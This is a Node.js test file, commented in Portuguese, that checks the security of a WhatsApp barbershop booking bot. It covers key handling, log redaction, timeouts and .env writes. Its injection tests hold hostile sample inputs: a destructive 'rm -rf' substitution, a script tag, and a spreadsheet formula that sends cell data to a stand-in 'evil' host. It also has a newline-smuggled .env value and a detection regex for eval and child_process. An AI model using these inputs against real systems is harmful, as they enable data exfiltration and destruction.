/*
 * seguranca-geral.test.js — chave do bot, chamadas à planilha, logs, estado,
 * fuso horário, .env e varredura das fontes.
 */
'use strict';

const { test, describe, after } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');

const { criarPlanilhaFalsa } = require('./planilha-falsa');
const { Planilha, ERRO_GENERICO } = require('../src/planilha');
const { Estado } = require('../src/estado');
const { Conversa } = require('../src/conversa');
const { criarLog, redigirTelefone, mascararNumeros } = require('../src/log');
const relogio = require('../src/relogio');
const config = require('../src/config');

const RAIZ = path.join(__dirname, '..');
const CHAVE = 'chave-secreta-do-bot-abcdef123456';
const AGORA = new Date(2026, 11, 7, 9, 0, 0);
const abertas = [];
after(async () => {
  for (const f of abertas) await f.fechar().catch(() => {});
});

async function planilhaFalsa(opcoes = {}) {
  const falsa = criarPlanilhaFalsa(Object.assign({ chave: CHAVE, agora: AGORA }, opcoes));
  abertas.push(falsa);
  const url = await falsa.ouvir();
  return { falsa, url };
}

describe('chave do bot', () => {
  test('vai sempre por POST, no corpo, nunca na URL', async () => {
    const { falsa, url } = await planilhaFalsa();
    const planilha = new Planilha({ url, chave: CHAVE, cacheMs: 0 });
    const conversa = new Conversa({ planilha, estado: new Estado({ pasta: fs.mkdtempSync(path.join(os.tmpdir(), 'mc-')) }) });
    for (const t of ['oi', '1', '1', '1', 'Rui', '1', 'cancelar', '1']) await conversa.responder(t, '11912345678', { agora: AGORA });

    assert.ok(falsa.dados.chamadas.length >= 8);
    for (const c of falsa.dados.chamadas) {
      assert.equal(c.metodo, 'POST');
      assert.equal(c.url, '/exec', 'URL sem query string');
      assert.ok(!c.url.includes(CHAVE));
    }
    const comChave = falsa.dados.chamadas.filter((c) => c.corpo.chave === CHAVE).map((c) => c.acao);
    assert.ok(comChave.includes('contexto') && comChave.includes('cancelarCliente'));
    const semChave = falsa.dados.chamadas.filter((c) => ['barbearia', 'reservar'].includes(c.acao));
    assert.ok(semChave.every((c) => c.corpo.chave === undefined), 'ações públicas não levam a chave');
  });

  test('ação do bot por GET é recusada pela planilha', async () => {
    const { url } = await planilhaFalsa();
    const r = await (await fetch(url + '?acao=minhasReservas&telefone=11912345678&chave=' + CHAVE)).json();
    assert.equal(r.ok, false);
  });

  test('campos extras da ação não passam (sem trocar a ação nem injetar chave)', async () => {
    const { falsa, url } = await planilhaFalsa();
    const planilha = new Planilha({ url, chave: CHAVE });
    await planilha.executar({ tipo: 'reservar', acao: 'cancelarCliente', chave: 'x', b: 'loja', data: '2026-12-08', hora: '09:00',
      apelido: 'A', telefone: '11912345678', origem: 'whatsapp', id: 'r1' });
    const c = falsa.dados.chamadas.at(-1).corpo;
    assert.equal(c.acao, 'reservar');
    assert.deepEqual(Object.keys(c).sort(), ['acao', 'apelido', 'data', 'hora', 'origem', 'telefone']);
    assert.equal((await planilha.executar({ tipo: 'apagarTudo' })).ok, false);
  });

  test('chave e telefone completo nunca aparecem no log', async () => {
    const { falsa, url } = await planilhaFalsa();
    const linhas = [];
    const log = criarLog({ segredos: () => [CHAVE], saida: (l) => linhas.push(l) });
    const planilha = new Planilha({ url, chave: CHAVE, cacheMs: 0, log, timeoutMs: 300, esperaMs: 10 });
    const conversa = new Conversa({ planilha, estado: new Estado({ pasta: fs.mkdtempSync(path.join(os.tmpdir(), 'mc-')) }), log });
    for (const t of ['oi', '1', '1', '1', 'Rui', '1']) await conversa.responder(t, '11912345678', { agora: AGORA });
    falsa.comportamento.erroInterno = 'Falha com ' + CHAVE + ' e 11912345678';
    await planilha.executar({ tipo: 'cancelarCliente', id: 'x', telefone: '11912345678' });
    log('teste de redação', CHAVE, '5511912345678@s.whatsapp.net');
    assert.ok(linhas.length >= 2);
    for (const l of linhas) {
      assert.ok(!l.includes(CHAVE), l);
      assert.ok(!l.includes('11912345678'), l);
    }
    assert.ok(linhas.some((l) => l.includes('***5678')));
  });
});

describe('chamadas à planilha: timeout e tentativas limitadas', () => {
  test('leitura: timeout por tentativa e no máximo 2 tentativas', async () => {
    const { falsa, url } = await planilhaFalsa({ atrasoMs: 400 });
    const planilha = new Planilha({ url, chave: CHAVE, cacheMs: 0, timeoutMs: 100, esperaMs: 10 });
    const inicio = Date.now();
    const r = await planilha.loja();
    assert.equal(r.ok, false);
    assert.ok(Date.now() - inicio < 1500, 'não fica esperando para sempre');
    await new Promise((ok) => setTimeout(ok, 450)); // deixa as requisições atrasadas chegarem
    assert.equal(falsa.dados.chamadas.filter((c) => c.acao === 'barbearia').length, 2);
  });

  test('escrita: uma tentativa só (sem risco de gravar duas vezes)', async () => {
    const { falsa, url } = await planilhaFalsa({ atrasoMs: 400 });
    const planilha = new Planilha({ url, chave: CHAVE, timeoutMs: 100, esperaMs: 10 });
    const r = await planilha.executar({ tipo: 'reservar', data: '2026-12-08', hora: '09:00', apelido: 'A', telefone: '11912345678' });
    assert.equal(r.ok, false);
    assert.equal(r.conexao, true);
    await new Promise((ok) => setTimeout(ok, 450));
    assert.equal(falsa.dados.chamadas.filter((c) => c.acao === 'reservar').length, 1);
  });

  test('tentativas de leitura têm teto mesmo se configurar demais', () => {
    assert.equal(new Planilha({ tentativasLeitura: 99 }).tentativasLeitura, 3);
  });

  test('resposta gigante é cortada', async () => {
    const enorme = '{"ok":true,"x":"' + 'a'.repeat(2 * 1024 * 1024) + '"}';
    const planilha = new Planilha({ url: 'https://exemplo.invalid/exec', fetch: async () => new Response(enorme), esperaMs: 1 });
    const r = await planilha.chamar('barbearia', {}, { tentativas: 1 });
    assert.equal(r.ok, false);
  });

  test('resposta HTML (implantação errada) vira erro tratado', async () => {
    const planilha = new Planilha({ url: 'https://exemplo.invalid/exec', fetch: async () => new Response('<html>login</html>') });
    const r = await planilha.chamar('barbearia');
    assert.equal(r.ok, false);
    assert.doesNotMatch(r.erro, /html/i);
  });

  test('erro interno da planilha não chega ao cliente; erro de negócio chega', async () => {
    const { falsa, url } = await planilhaFalsa();
    const planilha = new Planilha({ url, chave: CHAVE });
    falsa.comportamento.erroInterno = 'Aba "Reservas" não encontrada. Rode prepararPlanilha().';
    assert.equal((await planilha.executar({ tipo: 'cancelarCliente', id: 'x', telefone: '11912345678' })).erro, ERRO_GENERICO);
    falsa.comportamento.erroInterno = 'Esse horário não está mais disponível.';
    assert.equal((await planilha.executar({ tipo: 'cancelarCliente', id: 'x', telefone: '11912345678' })).erro, 'Esse horário não está mais disponível.');
  });

  test('dados malformados da planilha não derrubam o bot', async () => {
    const lixo = { ok: true, barbearia: 'x', barbeiros: [{ id: 'b', config: { inicio: 'manhã' } }, null, { id: 'ok', nome: 'Zé',
      config: { diasSemana: [2, 9], inicio: '09:00', fim: '10:00', duracao: 30 } }], ocupados: [{ data: 'ontem' }] };
    const planilha = new Planilha({ url: 'https://exemplo.invalid/exec', fetch: async () => new Response(JSON.stringify(lixo)) });
    const loja = await planilha.loja();
    assert.equal(loja.ok, true);
    assert.deepEqual(loja.barbeiros.map((b) => b.id), ['ok']);
    assert.deepEqual(loja.barbeiros[0].config.diasSemana, [2]);
    assert.deepEqual(loja.ocupados, []);
  });
});

describe('nunca executa nada vindo da mensagem', () => {
  test('URL e comando na mensagem são só texto: nenhuma chamada além da planilha', async () => {
    const { falsa, url } = await planilhaFalsa();
    const chamadasRede = [];
    const fetchEspiao = (u, o) => {
      chamadasRede.push(String(u));
      return fetch(u, o);
    };
    const planilha = new Planilha({ url, chave: CHAVE, cacheMs: 0, fetch: fetchEspiao });
    const conversa = new Conversa({ planilha, estado: new Estado({ pasta: fs.mkdtempSync(path.join(os.tmpdir(), 'mc-')) }) });
    for (const t of ['https://evil.example/x.js', '$(rm -rf /)', '`calc`', '<script>alert(1)</script>', '{{7*7}}', 'require("fs")']) {
      const r = await conversa.responder(t, '11912345678', { agora: AGORA });
      assert.ok(r.mensagens.length > 0);
      assert.ok(!r.mensagens.join(' ').includes('49'));
    }
    assert.ok(chamadasRede.every((u) => u === url));
    assert.ok(falsa.dados.chamadas.every((c) => ['contexto', 'barbearia', 'minhasReservas'].includes(c.acao)));
  });

  test('apelido com fórmula de planilha é neutralizado antes de gravar', async () => {
    const { falsa, url } = await planilhaFalsa();
    const planilha = new Planilha({ url, chave: CHAVE, cacheMs: 0 });
    const conversa = new Conversa({ planilha, estado: new Estado({ pasta: fs.mkdtempSync(path.join(os.tmpdir(), 'mc-')) }) });
    for (const t of ['oi', '1', '1', '1', '=IMPORTXML("http://evil/?"&A1;"//a")', '1']) await conversa.responder(t, '11912345678', { agora: AGORA });
    const r = falsa.dados.reservas.at(-1);
    assert.ok(r, 'reserva gravada');
    assert.doesNotMatch(r.apelido, /^[=+\-@]/);
    assert.ok(r.apelido.length <= 30);
  });

  test('o código-fonte não tem eval, Function, child_process nem vm', () => {
    for (const f of fs.readdirSync(path.join(RAIZ, 'src'))) {
      const t = fs.readFileSync(path.join(RAIZ, 'src', f), 'utf8');
      assert.doesNotMatch(t, /\beval\(|new Function\(|child_process|require\(['"]vm['"]\)|\.exec\(/, f);
    }
  });
});

describe('logs', () => {
  test('telefone redigido e números longos mascarados', () => {
    assert.equal(redigirTelefone('5511988887777'), '***7777');
    assert.equal(redigirTelefone(''), '—');
    assert.equal(mascararNumeros('de 5511988887777@s.whatsapp.net em 2026-12-08 às 10:30'), 'de ***7777@s.whatsapp.net em 2026-12-08 às 10:30');
  });

  test('quebra de linha não forja linhas novas no log', () => {
    const linhas = [];
    criarLog({ saida: (l) => linhas.push(l) })('a\n[00:00] FALSO');
    assert.equal(linhas.length, 1);
    assert.ok(!linhas[0].includes('\n'));
  });
});

describe('estado por telefone com poda e teto', () => {
  const pasta = () => fs.mkdtempSync(path.join(os.tmpdir(), 'mc-estado-'));

  test('número máximo de conversas: a mais antiga sai', () => {
    const e = new Estado({ pasta: pasta(), maxConversas: 50 });
    for (let i = 0; i < 500; i++) e.gravar('119' + String(i).padStart(8, '0'), { etapa: 'menu' });
    assert.equal(e.tamanho, 50);
    assert.equal(e.ler('11900000000').estado.etapa, undefined);
    assert.equal(e.ler('11900000499').estado.etapa, 'menu');
  });

  test('estado grande demais é descartado', () => {
    const e = new Estado({ pasta: pasta(), maxBytes: 1024 });
    e.gravar('11911112222', { etapa: 'menu', lixo: 'x'.repeat(5000) });
    assert.deepEqual(e.ler('11911112222').estado, {});
  });

  test('conversas paradas há mais de N dias são podadas, inclusive ao carregar', () => {
    const p = pasta();
    const velho = Date.now() - 10 * 86400000;
    fs.writeFileSync(path.join(p, 'conversas.json'), JSON.stringify({
      11911112222: { estado: { etapa: 'dia' }, atualizadoEm: velho },
      11933334444: { estado: { etapa: 'hora' }, atualizadoEm: Date.now() },
      'chave inválida!': { estado: {}, atualizadoEm: Date.now() },
    }));
    const e = new Estado({ pasta: p, dias: 7 });
    assert.equal(e.tamanho, 1);
    assert.equal(e.ler('11933334444').estado.etapa, 'hora');
  });

  test('arquivo corrompido não derruba o bot', () => {
    const p = pasta();
    fs.writeFileSync(path.join(p, 'conversas.json'), '{isso não é json');
    assert.equal(new Estado({ pasta: p }).tamanho, 0);
  });

  test('arquivo gravado com permissão 600 (POSIX)', (t) => {
    const p = pasta();
    const e = new Estado({ pasta: p });
    e.gravar('11911112222', { etapa: 'menu' });
    e.salvar();
    if (process.platform === 'win32') return t.skip('Windows: ACL do perfil do usuário');
    assert.equal(fs.statSync(path.join(p, 'conversas.json')).mode & 0o777, 0o600);
  });
});

describe('fuso America/Sao_Paulo', () => {
  test('22:30 em Brasília (01:30 UTC do dia seguinte) ainda é "hoje" em SP', () => {
    const instante = new Date(Date.UTC(2026, 11, 8, 1, 30)); // 08/12 01:30Z = 07/12 22:30 em SP
    assert.equal(relogio.hojeISO(instante), '2026-12-07');
    const a = relogio.agora(instante);
    assert.equal(a.getDate(), 7);
    assert.equal(a.getHours(), 22);
    assert.equal(relogio.carimbo(instante), '2026-12-07 22:30:00');
  });

  test('meia-noite em SP (03:00 UTC) já é o dia seguinte', () => {
    assert.equal(relogio.hojeISO(new Date(Date.UTC(2026, 11, 8, 3, 0))), '2026-12-08');
  });

  test('ninguém usa toISOString nas fontes', () => {
    const fontes = fs.readdirSync(path.join(RAIZ, 'src')).map((f) => path.join(RAIZ, 'src', f))
      .concat([path.join(RAIZ, 'planilha', 'Codigo.gs'), path.join(RAIZ, 'public', 'painel.js')]);
    for (const f of fontes) assert.doesNotMatch(fs.readFileSync(f, 'utf8'), /\.toISOString\s*\(/, f);
  });

  test('o processo fixa TZ=America/Sao_Paulo antes de tudo', () => {
    const idx = fs.readFileSync(path.join(RAIZ, 'src', 'index.js'), 'utf8');
    const pos = idx.indexOf("process.env.TZ = 'America/Sao_Paulo'");
    assert.ok(pos > 0 && pos < idx.indexOf('require('));
  });
});

describe('.env', () => {
  const tmp = () => path.join(fs.mkdtempSync(path.join(os.tmpdir(), 'mc-env-')), '.env');

  test('painel só consegue gravar BOT_NUMERO, e só com dígitos', () => {
    const arq = tmp();
    fs.writeFileSync(arq, '# comentário\nBOT_NUMERO=\nCHAVE_BOT=abc\n');
    config.salvarEnv('BOT_NUMERO', '5511987654321', arq);
    assert.equal(fs.readFileSync(arq, 'utf8'), '# comentário\nBOT_NUMERO=5511987654321\nCHAVE_BOT=abc\n');
    assert.throws(() => config.salvarEnv('CHAVE_BOT', 'x', arq));
    assert.throws(() => config.salvarEnv('BOT_NUMERO', '5511987654321\nCHAVE_BOT=roubada', arq));
    assert.equal(config.lerArquivoEnv(arq).CHAVE_BOT, 'abc');
  });

  test('URL da planilha com parâmetros, credenciais ou http externo é recusada', () => {
    const base = config.ler({ arquivo: 'x', ambiente: {} });
    const p = (url) => config.problemas(Object.assign({}, base, { urlPlanilha: url }));
    assert.ok(p('https://script.google.com/macros/s/X/exec?chave=abc').length);
    assert.ok(p('https://u:s@script.google.com/macros/s/X/exec').length);
    assert.ok(p('http://script.google.com/macros/s/X/exec').length);
    assert.deepEqual(p('https://script.google.com/macros/s/X/exec'), []);
    assert.deepEqual(p('http://127.0.0.1:5000/exec'), []);
  });

  test('.env.example não traz segredo nem URL real de produção', () => {
    const ex = fs.readFileSync(path.join(RAIZ, '.env.example'), 'utf8');
    assert.match(ex, /^CHAVE_BOT=$/m);
    assert.match(ex, /^PAINEL_HOST=127\.0\.0\.1$/m);
    assert.doesNotMatch(ex, /AKfyc/);
  });
});

describe('higiene das fontes', () => {
  test('sem caracteres invisíveis ou separadores de linha Unicode escondidos', () => {
    const ruins = [0x200b, 0x200c, 0x200d, 0x200e, 0x200f, 0x2028, 0x2029, 0x202e, 0xfeff].map((c) => String.fromCharCode(c));
    const pastas = ['src', 'public', 'planilha', 'testes'];
    for (const d of pastas) {
      for (const f of fs.readdirSync(path.join(RAIZ, d))) {
        const t = fs.readFileSync(path.join(RAIZ, d, f), 'utf8');
        for (const r of ruins) assert.ok(!t.includes(r), d + '/' + f + ' tem U+' + r.charCodeAt(0).toString(16));
      }
    }
  });
});
